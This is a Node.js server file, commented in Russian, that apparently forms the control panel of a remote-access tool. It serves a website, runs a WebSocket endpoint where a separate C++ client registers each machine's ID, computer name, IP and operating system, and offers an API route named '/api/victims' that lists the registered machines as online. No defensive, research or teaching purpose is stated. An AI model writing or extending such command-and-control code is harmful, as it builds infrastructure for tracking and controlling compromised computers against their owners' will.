const express = require('express');
const http = require('http');
const WebSocket = require('ws');
const path = require('path');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

// Раздаем статические файлы (сайт)
app.use(express.static(__dirname));

// Хранилище клиентов (в памяти)
let clients = [];

// API для сайта: получить список клиентов
app.get('/api/victims', (req, res) => {
    const list = clients.map(c => ({ 
        uid: c.uid, 
        pcName: c.pcName, 
        ip: c.ip, 
        os: c.os, 
        status: 'online' 
    }));
    res.json(list);
});

// WebSocket: сюда будет стучаться C++ клиент
wss.on('connection', (ws) => {
    console.log('Новый C++ клиент подключен');

    ws.on('message', (message) => {
        try {
            const data = JSON.parse(message);
            
            // Клиент регистрируется
            if (data.type === 'register') {
                clients.push({ 
                    uid: data.uid, 
                    pcName: data.pcName, 
                    ip: data.ip, 
                    os: data.os, 
                    socket: ws 
                });
                console.log(`Зарегистрирован: ${data.pcName}`);
            }
        } catch (e) {
            console.error('Ошибка:', e);
        }
    });

    ws.on('close', () => {
        clients = clients.filter(c => c.socket !== ws);
        console.log('Клиент отключен');
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Сервер запущен на порту ${PORT}`);
});